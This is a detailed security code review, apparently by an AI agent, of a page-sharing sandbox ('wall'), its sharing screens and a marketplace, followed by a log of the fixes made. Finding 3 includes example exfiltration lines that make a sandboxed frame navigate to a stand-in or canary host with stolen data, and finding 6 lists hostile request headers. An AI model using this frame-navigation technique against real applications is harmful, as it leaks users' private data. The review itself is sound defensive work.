---
status: active
---
# Pages sharing, tasks 17-22 (wall, sharing screens, marketplace): fresh code review 3

**Verdict: not ready to land. 1 blocker, 4 should-fix (findings 2-5), 8 notes (findings 6-13).** The wall itself is sound where it
runs: on the computer and on a phone's browser I could not make a walled page read the app, reach another page's document, or fetch
anything, and the token, owner, address-binding and 404 rules held under hostile requests. The blocker is the fallback, not the wall:
"other people's pages do not open where there is no wall" only applies to pages that have a program line, so most strangers' pages
still open in the old in-page frame on the Android app (where the wall is off) and on any phone that has no wall. Finding 2 is a
second way the phone page's policy can end up missing or contradicting the wall.

Reviewed: app repo `youcoded/`: the branch's own commits (`git log --first-parent`, `33c5db184..HEAD`, plus the wall commits
de3782d2c, 8530ad6c0, 7f80283e2, 55c757d11, 7f19b71e8 that predate the master merge); marketplace repo `wecoded-marketplace/`
`f3d2c82..HEAD`, own commit f00ab4f only. Read-only. Paths below are under `youcoded/desktop/src/` unless noted.

Ran (targeted only; no full suite, no `verify.sh`, no Gradle, nothing against the running app):
- 21 vitest files (`tests/wall/*` (9), `page-catalog`, `app-csp`, `remote-server`, `PageAddFlow`, `PageUpdates`, `PageListing`,
  `PageShareButton`, `PageApproval`, `page-sharing-service`, `pageshare-door-table`): 286 pass.
- `node scripts/wall-remote-check.cjs` (real RemoteServer + real Chromium, hostile page): 27/27 pass.
- `node scripts/wall-electron-check.cjs` (real Electron window under xvfb, hostile pages): 33/33 pass.
- `cd wecoded-marketplace && node --test scripts/pages/test/`: 112 pass.
- My own throwaway files, outside the repo, in `/tmp/claude-1000/s/582535481565/scratchpad/review3/`: `foreign.test.ts`,
  `cache.test.ts`, `privacy.test.ts`, `wallhttp.test.ts`, `name.test.ts` (run with
  `<desktop>/node_modules/.bin/vitest run --root . <file> --reporter=verbose --disable-console-intercept`) and `nav-exfil.cjs`
  (plain node + the repo's playwright-core). Each finding below says which one shows it.

## Blocker

### 1. BLOCKER. A stranger's page with no program line is not marked "from someone else", so the "no wall, no stranger's page" fallback never applies to it (`main/pages/pages-store.ts:150,194`, `renderer/components/wall/use-wall-frame.ts:26-28`, `renderer/components/pages/PageHost.tsx:1053,1058`)
`PageSummary.foreign` is only set when the page has a program line: `const trust = manifest.connections.some((m) => m.kind === 'program') ? await pageTrust(dir) : null;`
(line 150) and `...(trust?.foreign ? { foreign: true } : {})` (line 194). The renderer's fallback rule
`foreignPageNeedsWall(foreign)` is `foreign === true && !wallAvailable() && ...`, so for a stranger's page without a program it answers
"fine, open it" and `PageHost` draws it with `srcDoc` (the in-page frame that inherits the app's own policy), exactly what task 20's
agreed fallback says must not happen. Hosts with no wall today: the whole Android app (`ANDROID_WALL_PROVEN = false`), an Android
app paired to a computer (`remote-wall.ts` turns the wall off), a phone browser served by a dev server or over https, and a phone
browser whose host's wall listener failed to bind (port+1000 taken) or that signed in a moment before it came up (finding 11).
What a person experiences: add a page from a link on the phone app and, unless it happens to ask to run a program, it opens in the
old frame. The page's own `<meta>` policy still narrows it, so this is a missing layer, not an open door, but it is the layer the
wall exists to replace, and a stranger chooses whether to include a program line (leaving it out is the easy path).
Reproduced (`foreign.test.ts`): two stranger pages written as a link-origin record, one without and one with a program line.
Output: `noprog foreign = undefined  withprog foreign = true  trust noprog = {"foreign":true,"setHash":true}` and
`needs wall (noprog) = false`. So main knows (`trustOf` says foreign) but the list it hands the screen leaves the flag out.
No test covers the fallback at all (finding 4).
Fix: compute `pageTrust` for every page that has a share record or `.share` folder (it is one small file read; skip only when there
is no `.share` folder, which `pageTrust` already handles) and set `foreign` whenever it is true; keep the program-line need for the
acknowledgement card inside `page-connections.tsx` (it already checks `waitingPrograms.length`). Add the tests in finding 4.

## Should fix

### 2. SHOULD FIX (security). The phone page's policy can be missing entirely, or contradict itself, because the cached compressed copy of `index.html` ignores which body was asked for (`main/remote-server.ts:853-862,879`, `main/remote-asset-compression.ts:27-31`)
`sendStatic` removes the `<meta>` policy and adds a policy header only when the wall listener is up (line 853), but then asks
`this.assets.get(urlPath, encoding, data)` for the compressed bytes. That cache is keyed by encoding and URL only and returns the
first copy it made whatever `data` it is now given (its own header says files are content-hashed and never change; `index.html` is
not hashed and now changes with wall state). `index.html` is over the 1 KB compress threshold (the policy meta alone is ~1.5 KB), so
it goes through the cache. The `RemoteServer` object, and so its cache, lives across remote access being switched off and on.
Two orders, both reproduced against the real `RemoteServer.sendStatic` (`cache.test.ts`):
- Wall down first (not yet bound, port taken), then up: second answer carries the header that names the wall AND the old meta
  that does not. The browser enforces both; the wall frame is refused. Every page on that phone draws blank until the computer's
  app is restarted. Output: `wall UP : {"header":"default-src 'self'; ... frame-src ... http://box.ts.net:42139; ...","meta":true}`.
- Wall up first, then lost (a later switch off/on finds port+1000 taken): the cached body has no meta and the answer has no header.
  Output: `wall GONE : {"header":false,"meta":false}`. The phone's app page has no Content-Security-Policy at all, which
  undoes the 2026-10-30 audit F4 fix for that phone, in exactly the situation where wall frames are unavailable and the in-page
  frame (finding 1) is what shows strangers' pages.
Existing test (`wall-http-server.test.ts` last case) uses a body under 1 KB and no `Accept-Encoding`, so it never touches the cache.
Fix: do not send `index.html` through `CompressedAssets` (it is small), or key the cached copy by whether it was stripped
(`/index.html` vs `/index.html#wall`). Add a test with a >1 KB body and `accept-encoding: gzip` that flips the wall on and off.

### 3. SHOULD FIX. On a phone's browser (and the Android app once its wall is on) a walled page can carry text out of the app by navigating its own frame; the design's chosen transport did not remove this and the check only tested navigation back to the app (`main/wall/wall-policy.ts:44-57`, design "Changed while building" 37-38 and the same-origin caveat near line 1363)
The desktop has `wall-frame-guard.ts` precisely because "nothing in a browser's policy stops a script navigating its OWN frame,
`location = 'https://x.example/?' + whatItRead`". A phone's browser has no such hook. The design chose the second-port header route
over a same-listener path because the latter "lets the frame navigate itself off-site"; the header route does not change that: a
sandboxed frame without `allow-top-navigation` may still navigate itself anywhere, and `PAGE_WALL_CSP` has no way to forbid it
(`navigate-to` is not implemented in browsers). The design's own note says the walled page "CAN navigate its own frame" and checks
only that it "lands as a sandboxed, opaque-origin copy of the sign-in page".
Reproduced (`nav-exfil.cjs`): the page-kind CSP string copied from `PAGE_WALL_CSP` served from one origin, framed with
`sandbox="allow-scripts allow-forms"` from another; the page runs `location='http://127.0.0.1:<canary>/?stolen=PERSON-DATA'`.
Output: `canary hits: ["/?stolen=PERSON-DATA"]`.
What a person experiences: nothing. A stranger's page that is allowed to read the person's page data (or what its approved lines
return) can send it to the stranger's server from the phone, where on the computer the same attempt is cancelled. This is not worse
than before the wall (the in-page frame had the same hole, and `page-frame-guard.ts` says so), but the wall work presents it as
solved for phones.
Fix, in order of cost: (a) say it plainly in the design and the threat table (T1/T13) as a remaining phone gap; (b) have the host
page watch its own wall frame (it already listens for the frame's `message` events: a frame that navigated away stops sending the
handshake the page-kit sends on load, so the host can blank it); (c) serve the page's document with a tiny first-script that
refuses `location` changes is not enforceable against hostile script. Do not claim a fix without a real-browser check (extend
`wall-remote-check.cjs` with an off-site navigation case; today it has none).

### 4. SHOULD FIX (tests). The promise "other people's pages do not open where there is no wall" has no test, and the wall-host test pages never carry `foreign`
`rg foreignPageNeedsWall tests` finds nothing; `tests/wall/wall-frames.test.tsx`' fixture page has no `foreign`. Task 20 says the
fallback is "the agreed fallback" and finding 1 shows it can be wrong with all 21 targeted files green. Needed: (a) a store test that
a link-origin page with and without a program line both list `foreign: true`; (b) a `PageHost` test on a host with
`capabilities.wall: false` that a `foreign` page draws the notice and no `iframe` (and that a non-foreign page still gets `srcdoc`).

### 5. SHOULD FIX (privacy, known open gap). Everything the scanner calls "asked" travels in the shared package untouched, and the screen the sharer sees says nothing about it
State of today, precisely (reproduced, `privacy.test.ts`, real `prepareCopy`): a page folder holding an email address, a phone number,
an account number (9+ digits), `/home/<user>/...`, the computer user name and a `192.168.x.x` address across `page.html`,
`page.json` (description) and `page.md`. Result: `changes shown to the sharer: []`; seven "asked" findings
(`email-address, long-number, home-path, computer-user-name @ page.html; phone-number @ page.json; private-network-address,
computer-user-name @ page.md`); the staging copy, which is what gets zipped into the package, still contains every one of them.
- What is removed: device-connection addresses (replaced by a placeholder), `suggestedAutomations` (replaced), `data.json`
  ("Your entries", off unless the switch is turned on), `updatedAt`, dot-folders, files not named by the manifest.
- What is only counted: `prepare` returns `scan: { blocked: n, asked: n }` (`sharing-service.ts:172`); nothing in the renderer reads
  `scan.asked` (`rg "\.asked" renderer` has no use in the sharing screens). Publish checks only the `blocked` list
  (`buildFor`, `sharing-service.ts` near line 190), so a page with an email in it publishes to a public marketplace PR (permanent in
  git history) with no card, no tick and no mention.
- The "Share" step 1 is headed "What the assistant did" and lists only the removals above. Nothing in it claims the page was
  cleaned of personal details, but with an empty list under that heading a person will reasonably read "nothing to worry about".
- "Your entries" when switched on is scanned for `blocked` only; `asked` items in entries travel too.
Awaiting the owner's design choice, so no code fix proposed. Suggested interim, if the choice is slow: show the count with the
file names ("3 places that look personal: page.html, page.md") and require a tick, before step 2, for a public listing.

## Notes

### 6. NOTE. The wall registry is fail-open for a document whose opener's address was empty (`main/wall/wall-registry.ts:99`)
`if (e.peer && asker && !samePeer(...))`: a phone document opened with `peer: ''` (the host got no `remoteAddress` for its socket)
is not bound to any address, so another device on the tailnet that learned the token gets the document. Reproduced
(`wallhttp.test.ts`): `opener peer EMPTY string -> other device gets 200`. The listener's own binding to the tailnet address and a
128-bit token make this unlikely to matter, but the design says tokens are bound; for an `ownerPrefix: 'client:'` request treat
"no recorded peer" as a miss. Same file otherwise held: wrong peer, IPv4-mapped IPv6, trailing slash, upper-case token, absolute-form
request line, query string, POST/OPTIONS, `Host: evil.example`, `X-Forwarded-For` all answered as described (200 only for the exact
`GET /w/<32 hex>`; the rest the identical 404). A forward proxy that sends absolute-form request lines gets 404.

### 7. NOTE. No overall ceiling on walled bytes in main (`main/wall/wall-policy.ts:62-63`, `wall-registry.ts:73`)
Caps are per owner: 32 documents x 8 MB. A paired phone (the less-trusted door) can hold about 256 MB of the computer's main-process
memory per connection and the message limit is 50 MB, so a handful of connections or a script on one pushes the computer hard. Add a
global count/byte ceiling in the registry (and an idle expiry for a phone's documents, which today live until close or disconnect).

### 8. NOTE. The default app policy now allows `http://127.0.0.1:*` as a frame source in every build that does not pass a wall origin, including the desktop window (`shared/app-csp.ts:43`)
Only the Android bundled page needs that. On the desktop (and the phone's browser when its wall listener is down) the stamped
`<meta>` gains a loopback-any-port frame source nothing uses. With the wall on there is no in-page stranger frame left on the
desktop, so it is not exploitable, but it widens the app's own policy for no benefit. Make it an explicit option the Android build
sets. Android with the wall off: the router exemption (`WebViewUrlRouter.kt`, `isWallUrl`) lets a sub-frame go to
`http://127.0.0.1:<backendPort+1000>/w/<32 hex>` with no tap although nothing listens there; only a frame-capable stranger could use
it and the in-page frames carry `frame-src 'none'` through the page's own policy, so I found no use. The bridge check
(`HostJsBridge.tokenAccepted`) is the right gate: the token lives in the app page's address (`?bridgeToken=`), a walled frame's
`document.referrer` is origin-only (https to http downgrade plus `Referrer-Policy: no-referrer`) and the frame cannot read its
parent. I did not run the Kotlin tests or a WebView (not covered).

### 9. NOTE. The wall flag is read once at sign-in (`main/remote-server.ts:589-596`)
`startWall` is not awaited, and a phone that signs in before the listener has bound is told `wall: false` for that whole connection.
With finding 1 that means such a phone shows strangers' no-program pages in the old frame until it reconnects. Waiting for
`wallReady` (it is a promise that never rejects) before sending the handshake closes it.

### 10. NOTE. Names, descriptions and file names from a package accept text-direction and invisible characters (`main/pages/sharing/package-format.ts:143-145`, `wecoded-marketplace/scripts/pages/validate-package.mjs` twin)
The only checks are non-blank-after-`trim()` and length. `name.test.ts`: `"‮memit"` passes `reservedProblem` and the format
check (a right-to-left override), and a name made only of zero-width spaces passes `trim()`. A stranger's name is drawn in Add
popups, listings, the side list and update banners; an override can reorder the words next to it, a blank name draws as nothing.
The repo already has `PAGE_SESSION_HIDDEN_CHARS` (`shared/pages-types.ts:278`) for the same problem. Refuse or strip `\p{Cf}` in
name, description, connection sentences and file names in both validators.

### 11. NOTE. The marketplace pages list has no short-lived "offline" memory (`main/pages/sharing/page-catalog.ts:120-135,143-158`)
While offline, every `read()` re-reads the saved file and retries the network (up to the 10 s timeout) because the stale copy is not
remembered (`remember(..., keep=false)`); the listing page makes up to three such calls (`lookup`, `installs`, a second `lookup`).
`installs()` does not remember a failure either. A black-holed network makes opening a listing wait many seconds. Remember "failed
at <time>" for a minute. Also: the app caps the list at 4 MB and 2,000 rows while the Worker lets a row carry up to 24 KB of
connection lines, so a marketplace with a few hundred large pages makes the list stop loading (it then shows the stale copy
forever, with nothing saying so).

### 12. NOTE. Page settings asks main about a page named "" on every mount (`renderer/components/pages/PageSettings.tsx:48`)
`usePageShare(page?.id ?? '')` runs while the dialog is closed (page is null), so Pages and each open page send `pageshare:state`
with an empty id each time they mount; main answers NO_PAGE and the hook sets a failed state nobody sees. Harmless; skip the call
when there is no page. Also, `Cache-Control: public, max-age=300` on `GET /catalog/pages` (Worker) does nothing on a Worker
response unless a cache layer is in front, and a request without `If-None-Match` reads every page row from D1 each time.

### 13. NOTE (design). "From someone else" is decided by the share record, so a stranger's page that reaches the folder some other way is the person's own
`pageTrust` (`share-record.ts:119-133`) returns "own" when there is no `.share` folder at all. A page folder from a cloned
repository in `Projects/<x>/Pages/`, an unzipped download, or a plugin that wrote into Pages is therefore "own": no acknowledgement
card, no scrubbed environment, and (after finding 1 is fixed) still no wall fallback. Not new to this branch and not reachable from
the Add flow, but it is the honest answer to "what decides foreign": the record, nothing else. If the owner wants the guarantee to be
about content rather than route, the listing step needs to mark any page it did not create.

## What I checked and found sound
- **Wall registry** (`wall-registry.ts`): 128-bit hex token per open, `closeOwner` on window destroy/reload/crash, a window can only
  close its own token, one identical 404 for unknown / closed / expired / wrong path / wrong owner prefix / wrong peer, unfetched
  TTL, size and count caps. The `refetchWhileOpen` relaxation adds nothing a holder of the token could not already do: the token is
  only ever in the opener's frame `src`, a walled frame cannot read its own `location` across origins, and close revokes it.
  Remote check proves the main port never serves walled bytes.
- **Desktop frame guard and headers**: opaque origin, no storage, no `window.claude`/`require`, no parent access, no sibling access,
  no network (fetch, script, nested frame, other wall address), top navigation blocked, self-navigation blocked, popups go only to
  the app's handler, a wall address opened outside a frame is still sandboxed by the header (all in the Electron check, 33/33).
  An edited or switched page remounts its frame (the hook returns `opening` for a render) so the guard's "same address only" rule
  never blocks a legitimate new document. Per-kind headers (`PAGE_WALL_CSP`, `HTML_PREVIEW_WALL_CSP`, nosniff, CORP, no-referrer,
  no-store, permissions) are what the design lists.
- **Frames on the app's own origin**: `iframe-inventory.test.ts` plus my search: only `PageHost`, `HtmlView`, `EditorFrame` (office:)
  and the scripts-off thumbnail make frames. The wall-or-notice rule in `useWallFrame` never falls back to `srcdoc` when the wall
  is available and fails (shows the error with Try again).
- **Remote wall listener** (`wall-http-server.ts`, `remote-server.ts`): binds the same private address as the main listener and only
  after it; gone when remote access is off, Tailscale is down, or the server stops (tested and re-run); a bind failure only turns
  the wall off; port+1000 in range checks fail cleanly; `hostnameOf` only admits a plain host or bracketed IPv6 into the header
  (a hostile Host keeps the strict meta, tested); peer binding strips `::ffff:`; a phone's documents die with its connection;
  `Content-Length` and HEAD handled; request shapes in finding 6 all answered correctly. The real-browser check passes 27/27.
- **Android off means off**: `startWall` returns before binding when `local && !ANDROID_WALL_PROVEN`; `wallAdvertised()` is false;
  `wall:open` from that door answers `WALL_UNAVAILABLE`; `withWallForThisScreen` never turns a false into true. The widened
  `frame-src` changes nothing for in-page frames (intersection with the page's `default-src 'none'`). The JS bridge's token gate is a
  pure, unit-tested function and the token is not recoverable from a framed document by the routes I could think of (not run on a
  device).
- **Sharing screens** (`PageAdd`, `PageSharing`, `PageUpdates`, `use-page-share`, `PageSettings`, `PagesView`, `PageHost`): stranger
  text (name, description, owner login, connection sentences, program file names) is drawn as React text only; no
  `dangerouslySetInnerHTML`, no stranger-controlled `href`; name/description lengths and the owner pattern are bounded in main
  (`parseCatalogPages`, package format); "Not reviewed" is a fixed string next to the real facts, not text a package supplies;
  `openAddress` only opens URLs main wrote into the page's own record. The program tick is enforced in main
  (`pages-service.ts:395-401`: phone door refused `PROGRAMS_COMPUTER_ONLY`, foreign page needs `ACK_REQUIRED` per program id); the
  renderer's disabled button is only the display.
- **`pageshare:state` / `listing`**: take only a page id; the listing id comes from that page's own record; unknown id is
  `NO_PAGE`; the owner shown comes from the Worker's merge-history field, not the package.
- **`page-catalog.ts`**: https only, one allow-listed host, no redirects, timeout, byte cap while reading, per-row field validation,
  id pattern before it becomes part of a download address, `If-None-Match`, saved copy offline, cache written only from a 200 on
  the allow-listed host. `pluginsChanged()` only refreshes flags and is coalesced.
- **Marketplace**: `pages-pr-check.yml` checks out only the base commit, runs only base-tree scripts, passes every PR-controlled value
  as an env var that `run-check.mjs` validates (login, repo, sha, number) before use, requests `contents: read, pull-requests: write`,
  has no merge step (pinned by tests), and the app accepts a rejection reason only from `github-actions[bot]` AND the marker, which a
  commenter cannot spoof. The catalog source takes the owner from the folder's oldest commit's merged PR author and drops a row whose
  `meta.json` owner disagrees; the Worker refuses a page id that collides with another source (both directions, also against
  retired rows), keeps page rows out of `GET /catalog` and its ETag, serves `GET /catalog/pages` on its own version row, and the
  `/catalog/pages` route is registered before `/catalog/:id`. Nothing from a PR is executed or interpolated into a shell. The
  `catalog-ingest` push trigger runs master's own code with `pages/` as data.
- **Workbench-only drawings**: `useDrawnSlot` returns `null` before touching any state unless the build-time constant `__SHOOT__`
  is true (`VITE_SHOOT=1`; `vite.config.ts:145`); the R3/R4 files are only dynamically imported inside the `__SHOOT__` branch of
  `index.tsx`, so they are not in the real bundle; `DrawnAppSlot` renders an empty fragment; every edited real component passes
  `null` or `undefined` through when no drawing is given (`MarketplaceScreen`'s extra `hidden` class and `MarketplaceFilterBar`'s
  `pagesTab` are both conditional on the drawing). Cost in the real app: one empty component and a few `null` reads.
- **Tests and the load-sensitive fixes**: the gist-carrier change keeps a 20 MB case at the production chunk size
  (`chunkPackage(bytesOf(20 MB))` still asserts `<= CHUNK_BYTES`) and only the publish/read-back paths use a small chunk, which tests
  the same logic; the analytics test now releases every held request (a real race fixed, not a longer wait); the silent-catch scan
  now budgets CPU time with the repo's own `cpu-budget` helper and keeps a wide wall limit only as a hang guard. These were fixed.

## Not covered
- Kotlin: I did not run Gradle, the Kotlin tests, an emulator or a WebView; the Android findings are from reading
  (`WebViewUrlRouter.kt`, `HostJsBridge.kt`, `AppWebView.kt`, `MainActivity.kt`) and the desktop test that pins the offset.
- Cloudflare Worker D1 behaviour: I read the new SQL and routes and ran only the marketplace `scripts/pages` tests, not the Worker
  vitest suite; the catalog `upsert` guard and the new version-row upsert were reviewed by reading.
- The workflow was read, not run on GitHub; the "merge history" owner logic (`firstMerger`) was read against GitHub's API shape,
  not run against the real repository.
- Real-device and real-tailnet behaviour (NAT, subnet routers, `tailscale serve`, a phone's real browser cache) beyond the
  loopback stand-ins the existing checks use; a one-week-cached old `index.html` meeting the new wall (the policy is cached with it
  for `max-age=604800`) is plausible but unproven.
- Re-review of items already closed in reviews 1 and 2 (update flow, restore points, notes withholding), and the full
  `ShareDesignsR2/R3/R4` drawings beyond their use in the real build.
- The design deck rows / walkthrough answers (the brief's "broken promises" pass) were not traced; only the code was read.

## Round 1 — what was done
App repo commits (`youcoded/`, branch `session/90-pages-finish`); marketplace commit in `wecoded-marketplace/`. Design entries 52 to 56 in the technical design.
- **#1 (blocker), #4:** fixed and tested, `05a789566`. The list now asks `pageTrust` for every page; the Share/`NOT_YOURS` rule is built on it; `tests/pages-from-someone-else.test.ts` pins that list, trust, publish-hiding and withheld notes cannot disagree; `wall-frames.test.tsx` pins the no-wall fallback (the renderer rule itself was already right).
- **#2:** fixed, `fc5de5b50`. The compressed copy remembers a fingerprint of its source bytes; the review's flip-on-and-off case is a test.
- **#3:** the finding was partly wrong and partly right. The reproduction had no `frame-src` on the holding page; with the real app policy http addresses were already refused, but `https:` was allowed and carried data out (2 connections per case, shown). Fixed for a phone's browser in Chromium, `0df1aa316`: four off-site cases in `wall-remote-check.cjs`, 0 connections now. Firefox and Safari not run. Android: wall off; dropping `https:` there is a condition of switching it on (entry 52).
- **#5:** plumbing only, `559744d9a` (asked items returned, staged-copy replacement, nothing calls it). The wording/screen choice is left. Empty "What the assistant did": a label over an empty card; no picture exists.
- **#6** `41a202126`; **#7** `1fbc7b890`; **#8** `8d645db8e` (Kotlin WebViewUrlRouterTest 27 run, 0 failed); **#9** `f3d807abc`; **#10** `1537c98b0` (app) and marketplace `2a16c51`; **#11** `2bf6999fa`; **#12** `0ab5d73ee`: fixed with tests. Not done under #12: the Worker's `Cache-Control` and per-request D1 read.
- **#13:** unchanged by decision; written up as a known limit (entry 53). The plugin path already wrote a foreign record; pinned by a test, `773e95736`.
